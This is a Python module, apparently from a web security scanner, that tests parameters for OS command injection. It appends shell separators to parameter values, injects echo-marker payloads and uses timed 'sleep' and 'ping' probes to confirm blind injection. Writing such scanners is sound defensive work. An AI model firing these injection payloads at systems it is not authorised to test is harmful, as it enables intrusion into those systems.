import random
import re
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 40
DELAY = 5

SEPARATORS = [";", "|", "%0a", "%0d%0a", "&&", "||", "`", "$("]

# Subset for timing probes, bounds runtime
TIME_SEPARATORS = [";", "|", "%0a", "&&"]
TIME_PAYLOAD_UNIX = f"sleep {DELAY}"
TIME_PAYLOAD_WIN = f"ping -n {DELAY + 1} 127.0.0.1"


@Module(dependencies=["parameter-discovery"],
        description="Injects OS command-injection payloads (commix separators) into query/body/header positions, confirmed via marker echo + timing",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def CommandInjectionCheck(target, context):
    Positions = inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
    if not Positions:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {Pool.submit(CheckPosition, Position, context.rate): Position for Position in Positions}
        for Future in as_completed(Futures):
            Position = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(Key)
                Findings.append(Finding(f"OS Command Injection: {Position.label}", Url, severity="critical",
                                        module="command-injection-check", evidence=Hit))
    return Findings


def CheckPosition(position, rate):
    # 1) Result-based: echo a unique marker
    Marker = str(random.randint(100000000, 999999999))
    for Separator in SEPARATORS:
        Payload = f"{position.value}{Separator}echo {Marker}{Separator}"
        Response = position.Send(http, Payload, timeout=8, rate=rate)
        # Marker alone, not the echoed payload text
        if Response.status and Marker in Response.text and not re.search(rf"echo\W{{0,6}}{Marker}", Response.text):
            return f"Separator {Separator!r} in {position.label} echoed marker {Marker} back verbatim"

    # 2) Time-based blind, both OS families
    Start = time.time()
    position.Send(http, position.value, timeout=8, rate=rate)
    Baseline = time.time() - Start

    for Separator in TIME_SEPARATORS:
        for Command in (TIME_PAYLOAD_UNIX, TIME_PAYLOAD_WIN):
            Payload = f"{position.value}{Separator}{Command}{Separator}"
            Start = time.time()
            position.Send(http, Payload, timeout=DELAY + 8, rate=rate)
            Elapsed = time.time() - Start
            if Elapsed - Baseline > DELAY * 0.7:
                return f"Separator {Separator!r} with {Command!r} in {position.label} delayed response by {Elapsed - Baseline:.1f}s"
    return None


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
